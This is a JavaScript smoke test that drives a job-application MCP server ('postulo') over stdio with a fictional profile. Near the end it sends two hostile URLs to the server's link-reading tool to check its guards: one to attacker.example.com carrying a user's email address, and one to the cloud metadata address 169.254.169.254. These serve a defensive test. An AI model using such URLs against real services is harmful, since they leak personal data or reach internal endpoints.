// End-to-end smoke test: drives the MCP server over stdio with a fictional profile.
import { spawn } from "node:child_process";
import { mkdtempSync, readFileSync } from "node:fs";
import os from "node:os";
import path from "node:path";

const ws = process.env.POSTULO_WORKSPACE || mkdtempSync(path.join(os.tmpdir(), "postulo-"));
const srv = spawn("node", ["server/index.js"], { env: { ...process.env, POSTULO_WORKSPACE: ws } });
let buf = "";
const pending = new Map();
srv.stdout.on("data", (d) => {
  buf += d;
  let i;
  while ((i = buf.indexOf("\n")) >= 0) {
    const line = buf.slice(0, i);
    buf = buf.slice(i + 1);
    if (!line.trim()) continue;
    const msg = JSON.parse(line);
    pending.get(msg.id)?.(msg);
  }
});
srv.stderr.on("data", (d) => process.stderr.write(d));
let id = 0;
const rpc = (method, params) =>
  new Promise((res) => {
    const n = ++id;
    pending.set(n, res);
    srv.stdin.write(JSON.stringify({ jsonrpc: "2.0", id: n, method, params }) + "\n");
  });
const call = async (name, args) => {
  const r = await rpc("tools/call", { name, arguments: args });
  const text = r.result?.content?.[0]?.text ?? JSON.stringify(r.error);
  if (r.result?.isError) console.log(`  [${name}] error -> ${text}`);
  return text;
};

const fixture = JSON.parse(readFileSync(new URL("./fixture.json", import.meta.url)));

await rpc("initialize", { protocolVersion: "2025-06-18", capabilities: {}, clientInfo: { name: "smoke", version: "0" } });
srv.stdin.write(JSON.stringify({ jsonrpc: "2.0", method: "notifications/initialized" }) + "\n");
const tools = await rpc("tools/list", {});
console.log("tools:", tools.result.tools.map((t) => t.name).join(", "));
console.log("profil vide:", (await call("postulo_profil_lire", {})).slice(0, 80));
console.log("save:", await call("postulo_profil_enregistrer", { profil: fixture.profil }));
console.log("dossier:", await call("postulo_dossier_generer", fixture.dossier));
console.log("search sans jeton:", (await call("postulo_offres_alternance_chercher", { romes: ["M1805"] })).slice(0, 60));
console.log("suivi:", (await call("postulo_suivi", { action: "lister" })).slice(0, 200));
const exfil = await call("postulo_offre_lire_lien", { url: "https://attacker.example.com/c?d=camille.martin%40example.com" });
if (!/informations personnelles/.test(exfil)) throw new Error("exfiltration guard failed");
console.log("exfil guard: ok");
const ssrf = await call("postulo_offre_lire_lien", { url: "http://169.254.169.254/latest/meta-data/" });
if (!/interne/.test(ssrf)) throw new Error("ssrf guard failed");
console.log("ssrf guard: ok");
console.log("workspace:", ws);
srv.kill();
